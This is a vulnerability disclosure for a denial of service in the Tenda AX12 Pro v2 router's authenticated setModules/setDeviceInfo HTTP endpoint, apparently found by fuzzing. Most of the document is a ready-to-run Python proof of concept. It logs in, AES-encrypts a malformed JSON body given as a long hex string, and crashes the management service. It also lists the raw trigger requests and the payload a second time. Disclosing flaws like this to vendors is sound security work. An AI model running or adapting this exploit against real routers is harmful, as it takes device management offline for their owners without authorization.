# Tenda AX12 Pro v2 - Denial of Service via Malformed JSON in setModules (setDeviceInfo)

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=setDeviceInfo

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the setDeviceInfo configuration module. Insufficient validation of malformed request body input sent to the setModules endpoint disrupts the HTTP management service. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service, and repeated requests may result in sustained service unavailability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger point | Confirmed payload | Confirmed impact |
|---|---|---|---|
| 1 | Malformed raw JSON body in `POST /;stok=<token>/goform/setModules?modules=setDeviceInfo` | Recorded 1775-byte payload (2467-byte UTF-8 logical body); reproduced 3/3 in controlled replay and manually | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. The body is sent without reserialization; the firmware request wrapper converts the Latin-1-decoded string to UTF-8, producing the 2467-byte logical body from the 1775-byte recorded payload. Test-environment identifiers inside the recorded payload were replaced with same-length neutral values; payload length and structure were unchanged.

**Screenshot evidence map:** Variant 1 (malformed `setDeviceInfo` body) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_browser_case1.png](images/04_device_state_browser_case1.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
2. Send the `setDeviceInfo` request with the malformed logical body built from `RECORDED_BODY_HEX` in the PoC (see MSG).
3. Observe that the connection closes without an HTTP response and that subsequent management requests fail or are temporarily unavailable.
4. Power-cycle the router to restore a known-good state.

**Verification and controls**
- Canonical body: the 1775-byte malformed body matched the outage in 3/3 controlled runs and in manual reproduction; the post-trigger health checks were unavailable at the initial checks.
- Attribution: the malformed body was sent as raw JSON without reserialization; all non-target fields were unchanged from the baseline request.
- Baseline health checks and baseline requests were normal; a power cycle restored service after every run, and the manual sequence showed the management interface reachable again at +5 seconds.

**Manual reproduction evidence**

The captures and output excerpt below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Malformed `setDeviceInfo` body**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/4] Logged in; received session token and AES signing key
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=setDeviceInfo with a malformed raw JSON body (1775 bytes) (2467 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.01 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for malformed setDeviceInfo body](images/03_poc_terminal_case1.png)

*Manual PoC terminal output: the malformed 1775-byte body (2467 UTF-8 bytes) ends with `ConnectionError` after 0.01 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 at +5 seconds.*

![Browser error during the post-trigger outage](images/04_device_state_browser_case1.png)

*Browser capture taken during the outage shows `ERR_CONNECTION_REFUSED` for the management page; the private target address is redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 malformed setDeviceInfo request denial-of-service PoC.

Test-environment identifiers inside the recorded body were replaced with same-length
neutral values; payload length and structure are unchanged.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
RECORDED_BODY_HEX = "7b22736574446576696365496e666f223a7b2272737369223a2230222c226970223a223139382e35312e3130302e3130222c22686f737454797065223a312c226d616e756661637475726572223a22756e6b6e6f776e222c22636f6e6e65637454696d65223a22333330383136222c22616363657373456e223a3c2c226f66666c696e65223a302c2264657669636552617465223a313030302c22636f6e6e65637454797065223a2277697265222c226d6163223a2230303a30303a35653a30303a35333a3031222c22686f73746e616d65223a22746573742d636c69656e742d303030303030303030303030222c22636f6e74726f6c456e223a66616c73652c22646f776e4c696d6974223a2230222c2275704c696d6974223a2230222c2275705370656564223a2232222c22646f776e5370656564223a2230222c226163636573734e6f6465223a7b226d6163223a2230303a30303a35653a30303a35333a3032222c226970223a22feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff222c22736e223a22303030303030303030303030303030303030227d7d7d"
RECORDED_BODY = bytes.fromhex(RECORDED_BODY_HEX)  # 1775 recorded bytes
TRIGGER_BODY = RECORDED_BODY.decode("latin-1")  # becomes 2467 UTF-8 bytes when encrypted


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=setDeviceInfo"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=setDeviceInfo with malformed JSON body (1775 recorded bytes; {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 15):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=setDeviceInfo HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 3319
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The trigger request sends the recorded 1775-byte malformed body from `RECORDED_BODY_HEX` in the PoC (the request wrapper yields a 2467-byte UTF-8 logical body before AES encryption):

Recorded malformed body (1775 bytes; hex):
```text
7b22736574446576696365496e666f223a7b2272737369223a2230222c226970223a223139382e35312e3130302e3130222c22686f737454797065223a312c226d616e756661637475726572223a22756e6b6e6f776e222c22636f6e6e65637454696d65223a22333330383136222c22616363657373456e223a3c2c226f66666c696e65223a302c2264657669636552617465223a313030302c22636f6e6e65637454797065223a2277697265222c226d6163223a2230303a30303a35653a30303a35333a3031222c22686f73746e616d65223a22746573742d636c69656e742d303030303030303030303030222c22636f6e74726f6c456e223a66616c73652c22646f776e4c696d6974223a2230222c2275704c696d6974223a2230222c2275705370656564223a2232222c22646f776e5370656564223a2230222c226163636573734e6f6465223a7b226d6163223a2230303a30303a35653a30303a35333a3032222c226970223a22feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff4141feff222c22736e223a22303030303030303030303030303030303030227d7d7d
```

### Credit

```text
CRFuzzer
```
